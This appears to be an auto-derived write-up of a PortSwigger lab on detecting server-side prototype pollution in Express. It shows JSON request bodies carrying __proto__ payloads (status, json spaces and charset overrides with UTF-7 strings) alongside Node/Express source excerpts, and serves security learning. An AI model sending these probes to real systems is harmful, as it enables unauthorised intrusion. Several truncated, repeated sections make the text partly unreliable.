# Detecting server-side prototype pollution without polluted property reflection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-74B986D49DC648DE`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Prototype-Pollution/Prototype-7/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-7/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Detecting server-side prototype pollution without polluted property reflection! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Detecting server-side prototype pollution without polluted property reflection! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Detecting server-side prototype pollution without polluted property reflection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Identifying server-side prototype pollution
- Identifying server-side prototype pollution (command 2)
- Status code override
- Find a way to trigger an error response and take note of the default status code

## Tools

burpsuite

## Phases

### analysis: Identifying server-side prototype pollution

Home page: Login as user wiener: In here, we can update our billing and delivery address. Let's try to update it: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, county, sessionId in JSON format. If there's no error, the web application will respond us a JSON data: POST or PUT requests that submit JSON data to an application or API are prime candidates for this ki

Documented artifact:
{
    "username":"wiener",
    "firstname":"Peter",
    "lastname":"Wiener",
    "address_line_1":"Wiener HQ",
    "address_line_2":"One Wiener Way",
    "city":"Wienerville",
    "postcode":"BU1 1RP",
    "country":"UK",
    "isAdmin":false
}

### analysis: Identifying server-side prototype pollution (command 2)

Home page: Login as user wiener: In here, we can update our billing and delivery address. Let's try to update it: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /my-account/change-address, with parameter address_line_1, address_line_2, city, postcode, county, sessionId in JSON format. If there's no error, the web application will respond us a JSON data: POST or PUT requests that submit JSON data to an application or API are prime candidates for this ki

Documented artifact:
{
    "address_line_1":"Wiener HQ",
    "address_line_2":"One Wiener Way",
    "city":"Wienerville",
    "postcode":"BU1 1RP",
    "country":"UK",
    "sessionId":"3CDlQIVpMaczwnZCiGUZdpKd4MyD5BZW",
    "__proto__": {
        "foo": "bar"
    }
}

### analysis: Status code override

Server-side JavaScript frameworks like Express allow developers to set custom HTTP response statuses. In the case of errors, a JavaScript server may issue a generic HTTP response, but include an error object in JSON format in the body. This is one way of providing additional details about why an error occurred, which may not be obvious from the default HTTP status. Although it's somewhat misleading, it's even fairly common to receive a 200 OK response, only for the response body to contain an er

```js
function createError () {
    //...
    if (type === 'object' && arg instanceof Error) {
        err = arg
        status = err.status || err.statusCode || status
    } else if (type === 'number' && i === 0) {
    //...
    if (typeof status !== 'number' ||
    (!statuses.message[status] && (status > 400 || status >= 600))) {
        status = 500
    }
    //...
```

**Expected:** HTTP/1.1 200 OK
[...]
{
    "error": {
        "success": false,
        "status": 401,
        "message": "You do not have permission to access this resource."
    }
}

### analysis: Find a way to trigger an error response and take note of the default status code

To do so, we can try to provide an invalid syntax of JSON data in /my-account/change-address: As you can see, we've successfully triggered an error response, and the default status code is 400.

Documented artifact:
{
    "address_line_1":"Wiener HQ",
    "address_line_2":"One Wiener Way",
    "city":"Wienerville",
    "postcode":"BU1 1RP",
    "country":"UK",
    "sessionId":"3CDlQIVpMaczwnZCiGUZdpKd4MyD5BZW",
}

### analysis: Try polluting the prototype with your own `status` property

In here, I'll use "418 I'm tea pot" HTTP status code:

Documented artifact:
{
    "address_line_1":"Wiener HQ",
    "address_line_2":"One Wiener Way",
    "city":"Wienerville",
    "postcode":"BU1 1RP",
    "country":"UK",
    "sessionId":"3CDlQIVpMaczwnZCiGUZdpKd4MyD5BZW",
    "__proto__": {
        "status": 418
    }
}

### analysis: JSON spaces override

The Express framework provides a json spaces option, which enables us to configure the number of spaces used to indent any JSON data in the response. In many cases, developers leave this property undefined as they're happy with the default value, making it susceptible to pollution via the prototype chain. If we've got access to any kind of JSON response, we can try polluting the prototype with our own json spaces property, then reissue the relevant request to see if the indentation in the JSON i

Documented artifact:
{
    "address_line_1":"Wiener HQ",
    "address_line_2":"One Wiener Way",
    "city":"Wienerville",
    "postcode":"BU1 1RP",
    "country":"UK",
    "sessionId":"3CDlQIVpMaczwnZCiGUZdpKd4MyD5BZW",
    "__proto__": {
        "json spaces": 1
    }
}

### analysis: Charset override

Express servers often implement so-called "middleware" modules that enable preprocessing of requests before they're passed to the appropriate handler function. For example, the body-parser module is commonly used to parse the body of incoming requests in order to generate a req.body object. This contains another gadget that you can use to probe for server-side prototype pollution. Notice that the following code passes an options object into the read() function, which is used to read in the reque

```js
var charset = getCharset(req) || 'utf-8'

function getCharset (req) {
    try {
        return (contentType.parse(req).parameters.charset || '').toLowerCase()
    } catch (e) {
        return undefined
    }
}

read(req, res, next, parse, debug, {
    encoding: charset,
    inflate: inflate,
    limit: limit,
    verify: verify
})
```

### analysis: Add an arbitrary UTF-7 encoded string to a property that's reflected in a response

For example, foo in UTF-7 is +AGYAbwBv-:

Documented artifact:
{
    "address_line_1":"Wiener HQ",
    "address_line_2":"One Wiener Way",
    "city":"Wienerville",
    "postcode":"BU1 1RP",
    "country":"+AGYAbwBv-",
    "sessionId":"LVZ7jbWv3Msehakz2Pvdsg1trqHFnLH8"
}

### analysis: Repeat the first request

If you successfully polluted the prototype, the UTF-7 string should now be decoded in the response: Due to a bug in Node's _http_incoming module, this works even when the request's actual Content-Type header includes its own charset attribute. To avoid overwriting properties when a request contains duplicate headers, the _addHeaderLine() function checks that no property already exists with the same key before transferring properties to an IncomingMessage object: If it does, the header being proc

```js
IncomingMessage.prototype._addHeaderLine = _addHeaderLine;
function _addHeaderLine(field, value, dest) {
    // ...
    } else if (dest[field] === undefined) {
        // Drop duplicates
        dest[field] = value;
    }
}
```

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Prototype-Pollution/Prototype-7/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-7/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
